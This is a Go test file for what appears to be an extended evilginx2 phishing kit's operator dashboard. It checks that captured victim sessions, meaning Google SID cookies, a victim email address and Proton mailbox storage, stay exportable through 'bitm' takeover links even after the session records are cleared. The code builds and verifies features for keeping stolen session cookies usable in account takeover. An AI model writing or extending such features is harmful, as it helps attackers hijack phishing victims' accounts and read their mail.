package core

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"testing"

	"github.com/kgretzky/evilginx2/database"
)

func TestClearingSessionsKeepsBitmLinkRegistry(t *testing.T) {
	db, err := database.NewDatabase(filepath.Join(t.TempDir(), "links.db"))
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = db.Close() })
	ds := &DashboardServer{db: db, cfg: testCampaignConfig(), config: &DashboardConfig{Username: "admin", Password: "pw"}}

	if err := db.CreateSession("sid-cap", "google", "https://accounts.example.com/CcgLWFzw", "ua", "198.51.100.20"); err != nil {
		t.Fatal(err)
	}
	_ = db.SetSessionUsername("sid-cap", "victim@gmail.com")
	if err := db.SetSessionCookieTokens("sid-cap", map[string]map[string]*database.CookieToken{
		".google.com": {"SID": {Name: "SID", Value: "abc", Path: "/"}},
	}); err != nil {
		t.Fatal(err)
	}
	_ = db.SetSessionCustom("sid-cap", "bitm_token", "tok1234567890abcdef1234567890abcdef")
	_ = db.SetSessionCustom("sid-cap", "bitm_takeover_url", "https://accounts.example.com/__bitm/takeover?t=tok1234567890abcdef1234567890abcdef")
	_ = db.SetSessionCustom("sid-cap", "provider_storage", `{"u":"https://mail.proton.me/u/1/inbox","ls":{"ps-1":"state"},"ss":{}}`)

	w := httptest.NewRecorder()
	req := httptest.NewRequest(http.MethodPost, "https://panel.example/api/v1/sessions/clear", nil)
	ds.handleSessionsClear(w, req)
	if w.Code != http.StatusOK {
		t.Fatalf("clear status=%d body=%s", w.Code, w.Body.String())
	}
	if list, _ := db.ListSessions(); len(list) != 0 {
		t.Fatalf("sessions remain: %d", len(list))
	}
	link, err := db.GetBitmLink("tok1234567890abcdef1234567890abcdef")
	if err != nil || link == nil {
		t.Fatalf("bitm link lost after clearing sessions: %v", err)
	}
	if link.Username != "victim@gmail.com" || link.Phishlet != "google" || link.TakeoverURL == "" {
		t.Fatalf("unexpected saved link: %+v", link)
	}

	w2 := httptest.NewRecorder()
	ds.handleBitmLinks(w2, httptest.NewRequest(http.MethodGet, "https://panel.example/api/v1/bitm-links", nil))
	if w2.Code != http.StatusOK {
		t.Fatalf("bitm links status=%d body=%s", w2.Code, w2.Body.String())
	}
	var out struct {
		Links []map[string]interface{} `json:"links"`
		Total int                      `json:"total"`
	}
	if err := json.Unmarshal(w2.Body.Bytes(), &out); err != nil {
		t.Fatal(err)
	}
	if out.Total != 1 || len(out.Links) != 1 || out.Links[0]["username"] != "victim@gmail.com" {
		t.Fatalf("bitm links output = %+v", out)
	}
	if out.Links[0]["can_transfer"] != true {
		t.Fatalf("live link must remain transferable from its saved cookie snapshot: %+v", out.Links[0])
	}

	// The saved live link still exports its cookies after the session row is gone.
	w3 := httptest.NewRecorder()
	req3 := httptest.NewRequest(http.MethodGet, "https://panel.example/api/v1/bitm-links/tok1234567890abcdef1234567890abcdef/cookies", nil)
	req3.SetPathValue("token", "tok1234567890abcdef1234567890abcdef")
	ds.handleBitmLinkCookies(w3, req3)
	if w3.Code != http.StatusOK {
		t.Fatalf("live link cookies status=%d body=%s", w3.Code, w3.Body.String())
	}
	var payload struct {
		Count           int    `json:"count"`
		TargetURL       string `json:"target_url"`
		Username        string `json:"username"`
		LinkToken       string `json:"link_token"`
		ProviderStorage string `json:"provider_storage"`
		Cookies         []struct {
			Name string `json:"name"`
		} `json:"cookies"`
	}
	if err := json.Unmarshal(w3.Body.Bytes(), &payload); err != nil {
		t.Fatal(err)
	}
	if payload.Count != 1 || len(payload.Cookies) != 1 || payload.Cookies[0].Name != "SID" || payload.Username != "victim@gmail.com" || payload.LinkToken != "tok1234567890abcdef1234567890abcdef" {
		t.Fatalf("unexpected live link cookie payload: %+v", payload)
	}
	if payload.TargetURL == "" {
		t.Fatal("live link cookie payload has no target url")
	}
	if !strings.Contains(payload.ProviderStorage, `"ps-1":"state"`) {
		t.Fatalf("live link cookie payload lost provider storage: %q", payload.ProviderStorage)
	}
}
